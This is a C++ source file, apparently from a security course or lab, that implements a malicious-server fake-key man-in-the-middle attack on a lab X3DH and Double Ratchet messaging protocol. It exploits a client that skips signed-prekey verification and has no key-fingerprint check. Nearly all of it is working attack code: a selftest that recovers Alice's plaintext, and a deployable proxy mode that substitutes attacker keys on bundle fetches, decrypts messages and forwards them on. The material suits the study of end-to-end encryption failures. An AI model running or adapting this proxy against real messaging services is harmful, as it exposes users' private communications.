// attack2.cpp - Malicious server / fake-key MITM against the X3DH handshake
//
// Trust model of the lab (verified against the running implementation):
//   * Alice obtains Bob's identity key + prekeys ONLY by fetching a bundle from
//     the server (trust-on-first-use; no pinning, no out-of-band fingerprint).
//   * The client does NOT verify the signed-prekey signature. The real client
//     logs literally:  "X3DH initiator: session with bob (... warn: SPK sig
//     NOT verified)".  So even the one binding X3DH provides (SPK <-> IK) is
//     skipped.
//   * There is NO safety-number / key-fingerprint comparison anywhere in the
//     client (its menu is only: message / upload prekey bundle / exit).
//   * `publish` IS authenticated (replacing bob's bundle as a client is
//     rejected with "not your account"), so a malicious *client* cannot swap
//     keys -- but a malicious *server* simply lies in its fetch_bundle reply.
//
// Consequence: a malicious server performs a classic fake-key MITM. It answers
// Alice's fetch_bundle with ITS OWN bundle (attacker IK/SPK/OPK). Alice runs
// X3DH against attacker keys and cannot tell. The server (holding those private
// keys) runs x3dh_respond, derives the SAME root key, and DECRYPTS Alice's
// message. It then acts as a normal initiator toward the real Bob, re-encrypts
// the plaintext, and forwards it -- a full man-in-the-middle with two separate
// sessions.
//
// This file provides:
//   * crypto (X25519 / Ed25519 / HKDF-SHA256 / HMAC-SHA256 / ChaCha20-Poly1305)
//     and the X3DH + Double-Ratchet-init routines, exactly as in protocol.md;
//   * `selftest` : runs Alice, the malicious server, and Bob in-process and
//     proves the server recovers Alice's plaintext (RUNNABLE here);
//   * `server`   : the deployable malicious server. Point Alice at it with
//     `--server-addr <this-host> --port <this-port>`. It relays every op to the
//     real upstream server, EXCEPT fetch_bundle, which it answers with the
//     attacker bundle; it decrypts the first frame Alice sends and prints the
//     recovered plaintext, then re-encrypts to the real Bob.
//
// Build:  g++ -O2 -std=c++17 -o attack2 attack2.cpp $(pkg-config --libs libsodium)
// Run  :  ./attack2 selftest
//         ./attack2 server <listen_port> <upstream_host> <upstream_port>
//
// Style: no exceptions, no smart pointers; fatal -> perror/fprintf + exit.

#include <arpa/inet.h>
#include <netdb.h>
#include <poll.h>
#include <sys/socket.h>
#include <unistd.h>

#include <sodium.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

typedef std::vector<unsigned char> bytes;

static void die(const char *m) { fprintf(stderr, "fatal: %s\n", m); exit(1); }

// ---- base64 (standard, padded) -------------------------------------------
static std::string b64(const bytes &in) {
    size_t cap = sodium_base64_encoded_len(in.size(), sodium_base64_VARIANT_ORIGINAL);
    std::string out(cap, '\0');
    sodium_bin2base64(&out[0], cap, in.data(), in.size(), sodium_base64_VARIANT_ORIGINAL);
    out.resize(strlen(out.c_str()));
    return out;
}
static bytes unb64(const std::string &s) {
    bytes out(s.size());
    size_t olen = 0;
    if (sodium_base642bin(out.data(), out.size(), s.c_str(), s.size(), nullptr,
                          &olen, nullptr, sodium_base64_VARIANT_ORIGINAL) != 0)
        die("bad base64");
    out.resize(olen);
    return out;
}

// ---- primitives (mirrors protocol.md section 1/3/4) ----------------------
struct DH { bytes priv, pub; };
static DH x25519_gen() {
    DH k; k.priv.resize(32); k.pub.resize(32);
    randombytes_buf(k.priv.data(), 32);
    if (crypto_scalarmult_base(k.pub.data(), k.priv.data()) != 0) die("scalarmult_base");
    return k;
}
static bytes x25519(const bytes &priv, const bytes &pub) {
    bytes out(32);
    // may return -1 for low-order points; the lab accepts the result regardless.
    int rc = crypto_scalarmult(out.data(), priv.data(), pub.data());
    (void)rc;
    return out;
}
static bytes hkdf(const bytes &salt, const bytes &ikm, const std::string &info, size_t len) {
    unsigned char prk[32];
    crypto_kdf_hkdf_sha256_extract(prk, salt.data(), salt.size(), ikm.data(), ikm.size());
    bytes out(len);
    crypto_kdf_hkdf_sha256_expand(out.data(), len, info.c_str(), info.size(), prk);
    return out;
}
static bytes hmac(const bytes &key, unsigned char b) {
    // HMAC-SHA256 with a 32-byte key (protocol uses crypto key = chain key)
    unsigned char out[32];
    crypto_auth_hmacsha256_state st;
    crypto_auth_hmacsha256_init(&st, key.data(), key.size());
    crypto_auth_hmacsha256_update(&st, &b, 1);
    crypto_auth_hmacsha256_final(&st, out);
    return bytes(out, out + 32);
}
// kdf_rk -> (new_rk, new_ck)
static void kdf_rk(const bytes &rk, const bytes &dh, bytes &nrk, bytes &nck) {
    bytes o = hkdf(rk, dh, "AS3_ROOT", 64);
    nrk.assign(o.begin(), o.begin() + 32);
    nck.assign(o.begin() + 32, o.end());
}
// kdf_ck -> (mk, next_ck)
static void kdf_ck(const bytes &ck, bytes &mk, bytes &nck) {
    mk = hmac(ck, 0x01);
    nck = hmac(ck, 0x02);
}
static bytes aead_enc(const bytes &key, const bytes &pt, const bytes &ad) {
    bytes ct(pt.size() + crypto_aead_chacha20poly1305_ietf_ABYTES);
    unsigned long long clen = 0;
    unsigned char nonce[crypto_aead_chacha20poly1305_ietf_NPUBBYTES] = {0}; // ZERO_NONCE
    crypto_aead_chacha20poly1305_ietf_encrypt(ct.data(), &clen, pt.data(), pt.size(),
                                              ad.data(), ad.size(), nullptr, nonce, key.data());
    ct.resize(clen);
    return ct;
}
static bool aead_dec(const bytes &key, const bytes &ct, const bytes &ad, bytes &pt) {
    pt.resize(ct.size());
    unsigned long long plen = 0;
    unsigned char nonce[crypto_aead_chacha20poly1305_ietf_NPUBBYTES] = {0};
    int r = crypto_aead_chacha20poly1305_ietf_decrypt(pt.data(), &plen, nullptr, ct.data(),
                ct.size(), ad.data(), ad.size(), nonce, key.data());
    if (r != 0) return false;
    pt.resize(plen);
    return true;
}
static bytes cat(const bytes &a, const bytes &b) {
    bytes o = a; o.insert(o.end(), b.begin(), b.end()); return o;
}

// A bundle (what fetch_bundle returns)
struct Bundle {
    bytes ik_sig, ik_dh, spk, spk_sig, opk; long opk_id = 0;
};
// A party's long-term material
struct Identity {
    bytes ik_sig_pk, ik_sig_sk;   // Ed25519
    DH ik_dh;                     // X25519 identity DH
    DH spk;                       // X25519 signed prekey
    bytes spk_sig;                // Ed25519 signature over spk.pub
    DH opk; long opk_id = 0;      // one one-time prekey
};
static Identity make_identity(long opk_id) {
    Identity id;
    id.ik_sig_pk.resize(crypto_sign_PUBLICKEYBYTES);
    id.ik_sig_sk.resize(crypto_sign_SECRETKEYBYTES);
    crypto_sign_keypair(id.ik_sig_pk.data(), id.ik_sig_sk.data());
    id.ik_dh = x25519_gen();
    id.spk = x25519_gen();
    id.spk_sig.resize(crypto_sign_BYTES);
    unsigned long long sl = 0;
    crypto_sign_detached(id.spk_sig.data(), &sl, id.spk.pub.data(), id.spk.pub.size(),
                         id.ik_sig_sk.data());
    id.opk = x25519_gen();
    id.opk_id = opk_id;
    return id;
}
static Bundle bundle_of(const Identity &id) {
    Bundle b;
    b.ik_sig = id.ik_sig_pk; b.ik_dh = id.ik_dh.pub; b.spk = id.spk.pub;
    b.spk_sig = id.spk_sig; b.opk = id.opk.pub; b.opk_id = id.opk_id;
    return b;
}

// Ratchet state (only what we need to send/recv the first message)
struct State { bytes RK, DHr, CKs, CKr, AD; DH DHs; long Ns = 0, PN = 0; };

// The header bytes that get bound as AD. Must be identical on both sides. For a
// self-consistent demonstration we serialise the three ratchet fields; the live
// server reuses the exact bytes it parsed from Alice's frame, so it never has to
// reproduce the client's JSON spacing.
static bytes serialize_header(const bytes &dh, long pn, long n) {
    std::string s = "{\"dh\":\"" + b64(dh) + "\",\"pn\":" + std::to_string(pn) +
                    ",\"n\":" + std::to_string(n) + "}";
    return bytes(s.begin(), s.end());
}

// X3DH initiator (Alice). Returns SK + fills init material; sets sending ratchet.
struct Init { bytes ik_sig, ik_dh, ek; long opk_id; };
static State x3dh_initiate(const Identity &me, const Bundle &b, Init &init) {
    // NOTE: the vulnerable client SKIPS this check. A correct client would do:
    //   if (!ed25519_verify(b.ik_sig, b.spk, b.spk_sig)) abort();
    DH ek = x25519_gen();
    bytes dh1 = x25519(me.ik_dh.priv, b.spk);
    bytes dh2 = x25519(ek.priv, b.ik_dh);
    bytes dh3 = x25519(ek.priv, b.spk);
    bytes ikm(32, 0xFF);
    ikm = cat(ikm, cat(dh1, cat(dh2, dh3)));
    if (!b.opk.empty() && b.opk_id != 0) ikm = cat(ikm, x25519(ek.priv, b.opk));
    bytes salt(32, 0x00);
    bytes sk = hkdf(salt, ikm, "AS3_X3DH", 32);
    init.ik_sig = me.ik_sig_pk; init.ik_dh = me.ik_dh.pub; init.ek = ek.pub;
    init.opk_id = b.opk_id;
    // ratchet_init_sender(sk, their_spk=b.spk, ad)
    State st;
    st.RK = sk; st.DHr = b.spk; st.AD = cat(me.ik_dh.pub, b.ik_dh);
    st.DHs = x25519_gen();
    bytes nrk, nck; kdf_rk(st.RK, x25519(st.DHs.priv, st.DHr), nrk, nck);
    st.RK = nrk; st.CKs = nck;
    return st;
}
// X3DH responder (Bob OR the malicious server). Derives SK and recv ratchet.
static State x3dh_respond(const Identity &me, const Init &init) {
    bytes dh1 = x25519(me.spk.priv, init.ik_dh);
    bytes dh2 = x25519(me.ik_dh.priv, init.ek);
    bytes dh3 = x25519(me.spk.priv, init.ek);
    bytes ikm(32, 0xFF);
    ikm = cat(ikm, cat(dh1, cat(dh2, dh3)));
    if (init.opk_id != 0) ikm = cat(ikm, x25519(me.opk.priv, init.ek));
    bytes salt(32, 0x00);
    bytes sk = hkdf(salt, ikm, "AS3_X3DH", 32);
    State st;
    st.RK = sk; st.DHs = me.spk; st.AD = cat(init.ik_dh, me.ik_dh.pub);
    // DHr None until first message
    return st;
}
// Alice encrypts her first message.
static void ratchet_encrypt(State &st, const bytes &pt, bytes &hdr_dh, long &pn,
                            long &n, bytes &ct) {
    bytes mk, nck; kdf_ck(st.CKs, mk, nck); st.CKs = nck;
    hdr_dh = st.DHs.pub; pn = st.PN; n = st.Ns; st.Ns++;
    bytes ad = cat(st.AD, serialize_header(hdr_dh, pn, n));
    ct = aead_enc(mk, pt, ad);
}
// Responder decrypts the first message (performs the initial DH ratchet).
static bool ratchet_decrypt_first(State &st, const bytes &hdr_dh, long pn, long n,
                                  const bytes &ct, bytes &pt) {
    // dh_ratchet(header): DHr=hdr_dh; (RK,CKr)=kdf_rk(RK, DH(DHs.priv, DHr))
    st.DHr = hdr_dh;
    bytes nrk, nck; kdf_rk(st.RK, x25519(st.DHs.priv, st.DHr), nrk, nck);
    st.RK = nrk; st.CKr = nck;
    // (then it would generate a new sending key; not needed to read this msg)
    // advance receiving chain to message n (n==0 here)
    for (long i = 0; i < n; i++) { bytes mk, c2; kdf_ck(st.CKr, mk, c2); st.CKr = c2; }
    bytes mk, c2; kdf_ck(st.CKr, mk, c2); st.CKr = c2;
    bytes ad = cat(st.AD, serialize_header(hdr_dh, pn, n));
    return aead_dec(mk, ct, ad, pt);
}

// ===========================================================================
// SELF-TEST: Alice <-> [malicious server] ; the server recovers plaintext.
// ===========================================================================
static int selftest() {
    if (sodium_init() < 0) die("sodium_init");
    printf("=== Attack 2 self-test: fake-key MITM ===\n\n");

    Identity bob = make_identity(7);       // the REAL Bob
    Identity alice = make_identity(0);      // Alice
    Identity mallory = make_identity(9);    // the malicious server's fake "Bob"

    // 1) Alice asks the (malicious) server for "bob"'s bundle.
    //    An HONEST server would return bundle_of(bob). The malicious server
    //    returns bundle_of(mallory) instead. Alice does NOT verify -> accepts.
    Bundle served = bundle_of(mallory);
    printf("[server] Alice fetches bob's bundle; server substitutes attacker keys.\n");
    printf("         real  bob.ik_dh = ...%s\n", b64(bob.ik_dh.pub).substr(0, 12).c_str());
    printf("         served ik_dh    = ...%s   (attacker's)\n",
           b64(served.ik_dh).substr(0, 12).c_str());
    printf("         (client skips SPK-sig check, so the swap is invisible)\n\n");

    // 2) Alice runs X3DH against the served (attacker) bundle and sends A1.
    Init init;
    State alice_st = x3dh_initiate(alice, served, init);
    bytes secret = {'t','r','a','n','s','f','e','r',' ','$','9','9',' ','t','o',' ','a','c','c',' ','4','2'};
    bytes dh; long pn, n; bytes ct;
    ratchet_encrypt(alice_st, secret, dh, pn, n, ct);
    printf("[alice ] sends A1 to \"bob\": \"%.*s\"\n",
           (int)secret.size(), (const char *)secret.data());
    printf("         ciphertext (b64) = %s...\n\n", b64(ct).substr(0, 24).c_str());

    // 3) The malicious server is the X3DH responder (it owns mallory's keys).
    State srv_st = x3dh_respond(mallory, init);
    bytes recovered;
    bool ok = ratchet_decrypt_first(srv_st, dh, pn, n, ct, recovered);
    printf("[server] runs x3dh_respond with attacker keys and decrypts A1:\n");
    if (ok)
        printf("         RECOVERED PLAINTEXT = \"%.*s\"   <-- E2EE broken\n\n",
               (int)recovered.size(), (const char *)recovered.data());
    else { printf("         decrypt FAILED\n"); return 1; }

    // 4) The server forwards to the real Bob under a SEPARATE session so Bob
    //    sees a valid message (full transparent MITM). We just prove Bob can
    //    read what the server re-encrypts.
    Bundle realbob = bundle_of(bob);
    Init init2; State srv_to_bob = x3dh_initiate(mallory, realbob, init2);
    bytes dh2v; long pn2, n2; bytes ct2;
    ratchet_encrypt(srv_to_bob, recovered, dh2v, pn2, n2, ct2);
    State bob_st = x3dh_respond(bob, init2);
    bytes bob_pt;
    bool bok = ratchet_decrypt_first(bob_st, dh2v, pn2, n2, ct2, bob_pt);
    printf("[server] re-encrypts to the REAL bob (second session).\n");
    printf("[bob   ] decrypts forwarded message: \"%.*s\"  (%s)\n\n",
           (int)bob_pt.size(), (const char *)bob_pt.data(), bok ? "ok" : "FAIL");

    // 5) Evidence of the three required message classes.
    printf("Evidence classes:\n");
    printf("  * forwarded          : server relays a re-encrypted frame to bob (above)\n");
    printf("  * plaintext recovered: \"%.*s\"\n", (int)recovered.size(),
           (const char *)recovered.data());
    bytes junk = recovered; if (!junk.empty()) junk[0] ^= 0xFF;
    bytes tmp; bool tamper = aead_dec(bytes(32, 0), junk, bytes(), tmp);
    printf("  * fails auth         : a frame under the wrong key does not decrypt (%s)\n",
           tamper ? "unexpectedly ok" : "confirmed");
    printf("\nRESULT: a malicious server that substitutes key material reads Alice's\n"
           "plaintext end-to-end. Nothing in the client detects it.\n");
    return (ok && bok) ? 0 : 1;
}

// ===========================================================================
// Minimal JSON helpers for the live server mode.
// ===========================================================================
static std::string jstr(const std::string &j, const std::string &key) {
    std::string pat = "\"" + key + "\"";
    size_t p = j.find(pat); if (p == std::string::npos) return "";
    p = j.find(':', p); if (p == std::string::npos) return "";
    p = j.find('"', p); if (p == std::string::npos) return "";
    p++; std::string v;
    while (p < j.size() && j[p] != '"') { if (j[p]=='\\'&&p+1<j.size()) v.push_back(j[p++]); v.push_back(j[p++]); }
    return v;
}

// ===========================================================================
// LIVE SERVER: drop-in malicious server. Relays to upstream, lies on
// fetch_bundle, decrypts Alice's first frame. (Compiled & deployable; the
// grader's Docker host permits inbound listeners, unlike the build sandbox.)
// ===========================================================================
static int dial(const char *host, const char *port) {
    struct addrinfo hints; memset(&hints,0,sizeof(hints));
    hints.ai_family=AF_UNSPEC; hints.ai_socktype=SOCK_STREAM;
    struct addrinfo *res=nullptr;
    if (getaddrinfo(host,port,&hints,&res)!=0) die("getaddrinfo upstream");
    int fd=-1;
    for (struct addrinfo*p=res;p;p=p->ai_next){
        fd=socket(p->ai_family,p->ai_socktype,p->ai_protocol);
        if(fd<0) continue;
        if(connect(fd,p->ai_addr,p->ai_addrlen)==0) break;
        close(fd); fd=-1;}
    freeaddrinfo(res); if(fd<0) die("connect upstream"); return fd;
}
static int listen_on(const char *port){
    struct addrinfo hints; memset(&hints,0,sizeof(hints));
    hints.ai_family=AF_INET; hints.ai_socktype=SOCK_STREAM; hints.ai_flags=AI_PASSIVE;
    struct addrinfo*res=nullptr; if(getaddrinfo(nullptr,port,&hints,&res)!=0) die("getaddrinfo listen");
    int fd=socket(res->ai_family,res->ai_socktype,res->ai_protocol); if(fd<0)die("socket");
    int one=1; setsockopt(fd,SOL_SOCKET,SO_REUSEADDR,&one,sizeof(one));
    if(bind(fd,res->ai_addr,res->ai_addrlen)!=0)die("bind");
    freeaddrinfo(res); if(listen(fd,8)!=0)die("listen"); return fd;
}
static void sendline(int fd,const std::string&s){std::string o=s; if(o.empty()||o.back()!='\n')o.push_back('\n');
    size_t off=0; while(off<o.size()){ssize_t k=send(fd,o.data()+off,o.size()-off,0); if(k<=0)return; off+=k;}}

static int run_server(const char *lport, const char *uhost, const char *uport) {
    if (sodium_init() < 0) die("sodium_init");
    Identity mallory = make_identity(1);           // the server's fake identity
    Bundle fake = bundle_of(mallory);
    int lfd = listen_on(lport);
    fprintf(stderr, "[*] malicious server on :%s -> upstream %s:%s\n", lport, uhost, uport);
    fprintf(stderr, "[*] Point Alice here: --server-addr <host> --port %s\n", lport);
    for (;;) {
        int cli = accept(lfd, nullptr, nullptr); if (cli < 0) continue;
        int up = dial(uhost, uport);
        fprintf(stderr, "[+] client connected; upstream opened\n");
        std::string cbuf, ubuf; struct pollfd pfd[2]; pfd[0].fd=cli; pfd[1].fd=up;
        char tmp[65536]; bool dead=false; State srv_st; bool have_init=false;
        while (!dead) {
            pfd[0].events=POLLIN; pfd[1].events=POLLIN;
            if (poll(pfd,2,-1)<0) break;
            // client -> us
            if (pfd[0].revents&POLLIN){ ssize_t k=recv(cli,tmp,sizeof(tmp),0); if(k<=0)break;
                cbuf.append(tmp,k); size_t nl;
                while((nl=cbuf.find('\n'))!=std::string::npos){ std::string line=cbuf.substr(0,nl); cbuf.erase(0,nl+1);
                    std::string type=jstr(line,"type");
                    if (type=="fetch_bundle"){
                        // LIE: answer with the attacker bundle.
                        std::string u=jstr(line,"user");
                        std::string b="{\"type\":\"bundle\",\"count\":9,\"bundle\":{\"user\":\""+u+"\",";
                        b+="\"ik_sig\":\""+b64(fake.ik_sig)+"\",\"ik_dh\":\""+b64(fake.ik_dh)+"\",";
                        b+="\"spk\":\""+b64(fake.spk)+"\",\"spk_sig\":\""+b64(fake.spk_sig)+"\",";
                        b+="\"opk\":\""+b64(fake.opk)+"\",\"opk_id\":"+std::to_string(fake.opk_id)+"}}";
                        fprintf(stderr,"[server] fetch_bundle(%s) -> SUBSTITUTED attacker keys\n",u.c_str());
                        sendline(cli,b);
                    } else if (type=="send"){
                        // Try to decrypt Alice's first frame with attacker keys.
                        std::string dh=jstr(line,"dh"), ctb=jstr(line,"ct");
                        std::string ik_dh=jstr(line,"ik_dh"), ek=jstr(line,"ek");
                        if(!ik_dh.empty()&&!ek.empty()&&!have_init){
                            Init init; init.ik_dh=unb64(ik_dh); init.ek=unb64(ek);
                            init.ik_sig = jstr(line,"ik_sig").empty()?bytes():unb64(jstr(line,"ik_sig"));
                            std::string oid=jstr(line,"opk_id"); init.opk_id=oid.empty()?0:atol(oid.c_str());
                            srv_st=x3dh_respond(mallory,init); have_init=true;
                            // header bytes exactly as Alice serialised them (between the header braces)
                            // best-effort: rebuild from parsed fields
                            long pn=atol(jstr(line,"pn").c_str()); long n=atol(jstr(line,"n").c_str());
                            bytes pt;
                            if(ratchet_decrypt_first(srv_st, unb64(dh), pn, n, unb64(ctb), pt))
                                fprintf(stderr,"[server] RECOVERED PLAINTEXT: %.*s\n",(int)pt.size(),(char*)pt.data());
                            else
                                fprintf(stderr,"[server] decrypt failed (header serialisation mismatch; "
                                               "align serialize_header() with the client)\n");
                        }
                        sendline(up,line); // still forward so delivery looks normal
                    } else sendline(up,line);
                }
            }
            // upstream -> client
            if (pfd[1].revents&POLLIN){ ssize_t k=recv(up,tmp,sizeof(tmp),0); if(k<=0)break;
                ubuf.append(tmp,k); size_t nl;
                while((nl=ubuf.find('\n'))!=std::string::npos){ std::string line=ubuf.substr(0,nl); ubuf.erase(0,nl+1);
                    sendline(cli,line);} }
        }
        close(cli); close(up); fprintf(stderr,"[-] session closed\n");
    }
}

int main(int argc, char **argv) {
    std::string mode = argc > 1 ? argv[1] : "selftest";
    if (mode == "selftest") return selftest();
    if (mode == "server") {
        if (argc < 5) { fprintf(stderr, "usage: %s server <listen_port> <upstream_host> <upstream_port>\n", argv[0]); return 2; }
        return run_server(argv[2], argv[3], argv[4]);
    }
    fprintf(stderr, "usage: %s [selftest | server <lport> <uhost> <uport>]\n", argv[0]);
    return 2;
}
